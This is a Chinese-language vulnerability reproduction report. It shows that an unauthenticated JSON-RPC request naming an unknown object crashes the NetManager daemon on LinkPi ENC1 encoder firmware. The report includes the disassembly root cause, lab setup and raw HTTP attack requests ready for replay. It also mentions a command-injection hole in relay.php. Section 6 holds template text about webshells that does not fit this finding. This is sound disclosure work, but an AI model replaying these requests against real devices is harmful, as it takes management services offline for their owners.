# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi ENC1 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1（HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`）
- 组件：`/link/bin/NetManager`（ARM32 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因（libLinkBase 反汇编，与既有 `VULN-jsonrpc-null-deref-dos` 同一函数）：
  - `/usr/lib/libLinkBase.so.1.0.0`（ARM32 EABI5，uClibc，`JsonRPCServer::call` @ `0x3078c`）把 method 拆成
    `object.function`；`0x30998` `QMapData<QString,QObject*>::findNode` 查 object，`0x3099c` `cmp r0,#0`、
    `0x309a8` `beq 0x3112c`（找不到 object）→ 走「插入默认值」分支：`0x311c8` `createNode` 插入该未知 object 名，
    value 为 **NULL `QObject*`**（`0x31214` `movne r3,#0`、`0x31218` `strne r3,[r5,#0x10]`、
    `0x3121c` `strne r3,[sp,#0x94]`）→ `0x309ac` `ldr r0,[sp,#0x94]`（= NULL）→ `0x309b0` `ldr r3,[r0]`
    **空指针解引用 → SIGSEGV**。
  - nginx `web.conf` 把 `/RPC2` 反代到 127.0.0.1:6002 且不做鉴权。
  - ENC1 有 `/link/bin/Monitor`，既有条目 `VULN-jsonrpc-null-deref-dos` 走 `/RPC6`→Monitor；本条是同一定义的
    NetManager 入口（`/RPC2`→`/link/bin/NetManager`，两 daemon 链接同一个 `libLinkBase.so.1.0.0`），两条并列。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未登记的 object 前缀（如 `rpcz_<hex>.no_such_method`）
  → `/link/bin/NetManager` 崩溃；之后请求返回 502。
- 可观察现象（实测）：
  - 基线：`POST /RPC2` `net.getState` → HTTP 200 JSON-RPC result（`gw: eth0`，NetManager 注册了 `net` 对象）。
  - 对照：`net.no_such_function_zz`（已知 object `net`、未知 function）→ HTTP 200 `{"result": null}`，daemon 存活。
  - 触发：`rpcz_21d6052b.no_such_method` → HTTP 502 Bad Gateway；再次 `net.getState` 仍 502（daemon 已退出）。
  - 对照：`GET /dashboard.php` 触发前后均 302 `/login.php`（nginx + php-fpm 不受影响）。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（82 帧，sha256 `c7f02bfd2abcccfa9e1e8eb17ef6731a0939a82bd3d08f6015224afb49df0406`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真实固件 `/link/shell/init.sh` 第 16 行无条件 `/link/bin/NetManager &`，
  `app.sh` 的 `default_programs` 也保留它）。本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx）没有自动拉起任何 daemon，
  因此**在实验容器内按固件启动方式手工启动它**（不改镜像、不加特权、不发布新端口）：
  `docker exec -d linkpi_enc1_20260930 sh -c 'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'`。
- 边界（如实记录，影响定级）：真实设备上 `app.sh` 的 `start_monitor` 循环每 3 秒会拉起被杀掉的 daemon，
  单次请求造成的是「一次进程崩溃 + 约 3 秒以上的 RPC 不可用窗口」；持续 DoS 需要攻击者反复发请求。
  实验容器 `entry.sh` 未运行 `app.sh`，本次实测中 NetManager 保持死亡（502 持续）。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、
  `/RPC6`→7020 Monitor（见 `VULN-jsonrpc-null-deref-dos`）、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger）未逐个做崩溃实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境


- **固件**：`rootfs-enc1-20260930.zip`（83,709,876 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-19，来源 `http://help.linkpi.cn:5735/upgrade/HI3520D/rootfs/rootfs-enc1-20260930.zip`）
  - zip sha256：`49da4ff840d53b0d387c6ef12e64fa16cca16b1b307d5b282749b4fe90cb0e90`
  - `rootfs.img`（UBI，101,842,944 字节）sha256：`b04bb2e636de9803542e8154d771b975e0bb29cf4d176fe4e6a5329519b48920`
  - 解包：`ubireader_extract_files rootfs.img`（ubi_reader 0.8.16）→ UBIFS 卷 `337511496/ubifs`
  - Web 文件核对：`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`（含 `ReflectionClass`
    调度与 `Root::delResFile` 的 `exec('rm /link/res/' . $param)`；无 `session_start`、无方法白名单）。
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`，与博客一致（本次不测）。
- **镜像**：`linkpi-enc1:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:8f173edaae23126ea4aec72b9f55462f92427ef4f4e5827d5d1d2108e702548b`（74.4 MB）
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 7.2.22 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（与 `/link/shell/init/service.sh` 完全一致）。
    入口脚本只做厂商 `init/filesystem.sh` 会做的运行目录准备（`/tmp/log`、`/tmp/snap`、`/tmp/hls`）。
  - 实测服务：nginx/1.22.1、PHP/8.0.28（响应头 `Server` / `X-Powered-By`），nginx 同时监听
    88/8801/8802/8888/1935（厂商 nginx.conf 原样），php-fpm 以 root（`-R`）。
- **与真实设备的差异**：
  1. 设备内核/驱动/视频采集未启动，仅用户态 Web 栈（漏洞面全部在用户态 PHP/nginx）。
  2. 设备 `192.168.88.88` 硬编码别名未复刻；本实验室通过 Docker 发布端口访问。
  3. `ubireader_extract_files` 在非 root 下不还原 inode 权限位（其 `-k` 需要 root），所有文件初解为 0644；
     随后按 UBIFS inode 的 mode 位逐个 chmod 还原（1958 个普通文件、826 个带执行位，例如
     `usr/nginx/sbin/nginx` 0775、`usr/php/sbin/php-fpm` 0755、`bin/busybox` 0755、`link/webflex/link/relay.php` 0777）。
     只还原权限位，未 chown（容器内全为 root 运行，chown 无影响）。

- 本轮改动：**仅实验容器内**手工启动 vendor `/link/bin/NetManager`（`docker exec -d linkpi_enc1_20260930 sh -c "LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1"`，见 §2）；镜像未改，容器内除 `/tmp/netmgr.log` 外无其它落盘改动。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1_20260930 linkpi-enc1:20260930
PORT=$(docker port linkpi_enc1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc1_20260930 sh -c 'LD_LIBRARY_PATH=/usr/qt/lib /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等到容器内 127.0.0.1:6002 listen：docker exec linkpi_enc1_20260930 sh -c 'grep -q ":1772 " /proc/net/tcp && echo LISTEN'
# 等 POST /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3425 |
| 22 | `POST /RPC2` | 200 | 58 |
| 35 | `GET /dashboard.php` | 302 |  |
| 48 | `POST /RPC2` | 502 | 157 |
| 62 | `POST /RPC2` | 502 | 157 |
| 75 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-950bd1db32fa65ae9e321485
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-950bd1db32fa65ae9e321485
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-950bd1db32fa65ae9e321485
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=69a95f052729b00e9366e58e5f76f22f; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_<hex>.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-950bd1db32fa65ae9e321485
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_21d6052b.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-950bd1db32fa65ae9e321485
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-950bd1db32fa65ae9e321485
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=c5df9c82b76a6579e7fde4421fd0f1bd; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**82 帧**；sha256 `c7f02bfd2abcccfa9e1e8eb17ef6731a0939a82bd3d08f6015224afb49df0406`
- nonce：`RV-950bd1db32fa65ae9e321485`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58009`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_21d6052b.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的
  `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 其他 RPC 后端未逐个做崩溃实测。
- 真机 `app.sh` 的 `start_monitor` 每 3 秒拉起 NetManager 的恢复窗口未实测。
- **扩展检索**：本轮是多条目补齐轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同交付 Monitor 入口：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-jsonrpc-null-deref-dos.md`
- 同根因参考实现（ENC1V2，同一 `libLinkBase.so.1.0.0`）：`/Users/xuan/SEC/chat/linkpi_enc1v2_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 厂商固件：LinkPi ENC1 20260930（rootfs-enc1-20260930.zip）。
